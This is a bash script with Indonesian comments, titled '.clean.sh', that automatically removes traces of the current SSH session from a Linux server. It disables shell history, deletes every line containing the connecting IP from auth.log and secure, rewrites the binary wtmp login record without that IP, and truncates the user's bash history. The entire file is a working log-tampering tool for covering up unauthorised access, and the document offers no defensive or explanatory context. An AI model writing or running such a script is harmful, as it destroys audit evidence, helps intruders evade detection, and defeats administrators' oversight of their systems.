#!/bin/bash
# Nama: .clean.sh
# Fungsi: Auto-detect IP & wipe traces

# 1. Matikan history untuk sesi ini segera
set +o history

# 2. Deteksi IP Koneksi saat ini secara otomatis
# SSH_CLIENT berisi: "IP_CLIENT PORT_CLIENT PORT_SERVER"
MY_IP=$(echo $SSH_CLIENT | awk '{print $1}')
MY_USER=$(whoami)

if [ -z "$MY_IP" ]; then
    echo "Gagal mendeteksi IP. Pastikan kamu terhubung via SSH."
    exit 1
fi

# 3. Hapus Jejak di Log Teks (auth.log / secure)
[ -f /var/log/auth.log ] && sed -i "/$MY_IP/d" /var/log/auth.log
[ -f /var/log/secure ] && sed -i "/$MY_IP/d" /var/log/secure

# 4. Hapus Jejak di Log Biner (wtmp / last)
if [ -f /var/log/wtmp ]; then
    utmpdump /var/log/wtmp > /tmp/wtmp.txt
    sed -i "/$MY_IP/d" /tmp/wtmp.txt
    utmpdump -r /tmp/wtmp.txt > /var/log/wtmp
    rm /tmp/wtmp.txt
fi

# 5. Bersihkan Lastlog & History File
lastlog -u $MY_USER -t 0 2>/dev/null
truncate -s 0 ~/.bash_history

# 6. Self-Destruct History & Exit
echo "Pembersihan untuk IP $MY_IP selesai."
history -c && history -w && exit
